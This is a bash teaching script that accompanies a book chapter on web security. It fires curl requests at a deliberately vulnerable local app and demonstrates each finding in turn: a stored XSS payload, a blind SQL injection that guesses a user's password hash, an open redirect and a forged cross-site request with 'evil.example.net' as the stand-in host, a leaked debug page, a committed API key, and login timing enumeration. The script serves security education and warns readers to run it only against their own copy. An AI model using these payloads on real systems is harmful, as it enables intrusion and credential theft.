#!/usr/bin/env bash
# The requests of Chapter 26, against a starter running on localhost:4000
# with a fresh database. Run them one at a time while you read the chapter,
# or all at once to see every finding. Only use this against your own copy.
set -u
base=http://localhost:4000

echo "== setup: ana and three snippets (1 private, 2 and 3 public)"
curl -s -c jar -o /dev/null -d "name=ana&password=correct+horse+battery" $base/register
curl -s -b jar -o /dev/null -d "title=Server+notes&body=db+password+is+in+the+vault" $base/snippets
curl -s -b jar -o /dev/null -d "title=Deploy+checklist&body=go+build&public=on" $base/snippets
curl -s -b jar -o /dev/null --data-urlencode "title=<img src=x onerror=alert(1)>" -d "body=hello&public=on" $base/snippets

echo "== stored XSS"
curl -s $base/ | grep onerror

echo "== private snippet: page, then raw"
curl -s -i $base/snippets/1 | head -1
curl -s $base/snippets/1/raw; echo

echo "== SQL error text"
curl -s "$base/?sort=nosuchcol"

echo "== SQL injection: right guess gives an error, wrong guess a page"
for guess in '$2a' 'xxx'; do
  curl -s -o /dev/null -w "$guess %{http_code}\n" -G \
    --data-urlencode "sort=CASE WHEN (SELECT substr(CAST(password_hash AS TEXT),1,3) FROM users WHERE name='ana')='$guess' THEN abs(-9223372036854775808) ELSE s.id END" $base/
done

echo "== open redirect"
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  -d "name=ana&password=correct+horse+battery&next=https://evil.example.net/" $base/login

echo "== debug page"
curl -s $base/debug/vars | head -3

echo "== export with the committed key"
curl -s "$base/export?key=sk-fake-7c1e9a40b2d84f6e93a5c0d1" | head -c 120; echo

echo "== login timing: existing and unknown name"
for n in ana nobody; do
  curl -s -o /dev/null -w "$n %{http_code} %{time_total}s\n" -d "name=$n&password=wrong+password" $base/login
done

echo "== cross-site POST with ana's cookie"
curl -s -b jar -o /dev/null -w '%{http_code} %{redirect_url}\n' -X POST \
  -H "Sec-Fetch-Site: cross-site" -H "Origin: https://evil.example.net" $base/snippets/2/delete
